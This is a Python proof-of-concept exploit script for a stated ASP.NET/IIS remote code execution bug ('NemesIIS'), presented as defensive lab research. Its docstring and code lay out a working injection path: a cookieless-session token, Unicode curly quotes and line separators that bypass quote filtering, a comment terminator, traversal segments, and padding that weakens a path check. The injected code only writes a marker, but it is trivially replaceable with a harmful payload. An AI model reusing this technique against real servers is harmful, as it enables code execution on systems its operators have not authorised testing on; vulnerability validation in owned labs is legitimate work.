#!/usr/bin/env python3
"""
Defensive-research proof of concept for CVE-2026-142748 ("NemesIIS").

Reproduces the core primitive of the real bug: an attacker-controlled value
from the request path is embedded, unescaped, into source code that the
ASP.NET runtime compiler builds and runs. The real vulnerability affects
classic ASP.NET on .NET Framework (3.5, and 4.6.2 through 4.8.1 unpatched)
hosted on IIS. ASP.NET Core and .NET 5 or later are not affected.

This script sends ONE crafted HTTP GET request and looks for a marker string
and a response header set by the injected code. The injected payload only
writes an inert marker, it performs no destructive action, no data access,
and no second stage. Run this only against a lab target you built yourself
and control, never against a host you do not own or have not been
authorized to test.
"""

import argparse
import random
import sys
import urllib.parse
import urllib.request


def build_exploit_path(nonce: str, page: str, depth: int) -> str:
    """Construct the crafted URL path for CVE-2026-142748.

    Order, percent encoded:
      /(X(A))/  <- cookieless session token the ISAPI filter parses by
                   default, even when the app does not use cookieless
                   sessions
      U+201C    <- Unicode open curly quote, a legal path character that
                   also opens a VB.NET string literal, used instead of the
                   blocked ASCII double quote to break out of the real
                   #ExternalSource("...",1) literal
      U+201D    <- matching close curly quote
      U+2028    <- Unicode line separator, used as the line break between
                   injected statements
      Response.Write(...)        <- writes the proof marker to the body
      U+2028
      Response.AddHeader(...)    <- sets the proof marker header
      '         <- VB.NET comment, swallows the rest of the real line
      /... * depth + page        <- the request must still resolve to a
                                     real, existing .aspx file on disk for
                                     the runtime compiler to be invoked
      padding                    <- pushes the path past the length where
                                     the suspicious-path check is weaker
    """
    line1 = f'Response.Write("NEMESIIS-RCE:{nonce}")'
    line2 = f'Response.AddHeader("X-NemesIIS","{nonce}")'

    enc1 = urllib.parse.quote(line1, safe="")
    enc2 = urllib.parse.quote(line2, safe="")

    path = (
        "/(X(A))/"
        + "%E2%80%9C"
        + "%E2%80%9D"
        + "%E2%80%A8"
        + enc1
        + "%E2%80%A8"
        + enc2
        + "%27"
        + "/"
        + ("..." * depth)
        + page
        + "A" * 2000
    )
    return path


def main() -> int:
    parser = argparse.ArgumentParser(description="CVE-2026-142748 (NemesIIS) proof of concept")
    parser.add_argument("--target", required=True, help="Base URL of the lab target, e.g. http://target:8080")
    parser.add_argument("--nonce", default=hex(random.getrandbits(64))[2:], help="Marker string (default: random hex)")
    parser.add_argument("--page", default="/target.aspx", help="Path to an existing .aspx file on the target")
    parser.add_argument("--depth", type=int, default=0, help="Number of /... traversal segments before --page")
    args = parser.parse_args()

    path = build_exploit_path(args.nonce, args.page, args.depth)
    url = args.target.rstrip("/") + path

    try:
        req = urllib.request.Request(url, headers={
            "User-Agent": "NemesIIS-PoC-lab-only/1.0",
            "Accept": "text/html",
            "Connection": "close",
        })
        with urllib.request.urlopen(req, timeout=10) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            header_val = resp.getheader("X-NemesIIS", "")
            status = resp.status
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", errors="replace")
        header_val = e.headers.get("X-NemesIIS", "")
        status = e.code
    except Exception as e:
        print(f"NOT VULNERABLE: no marker observed ({e})", file=sys.stderr)
        return 1

    body_match = f"NEMESIIS-RCE:{args.nonce}" in body
    header_match = header_val == args.nonce

    print(f"HTTP {status}, X-NemesIIS: {header_val}")

    if body_match and header_match:
        print("VALIDATED: NemesIIS marker and header observed, target executed injected code")
        return 0

    print("NOT VULNERABLE: no marker observed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
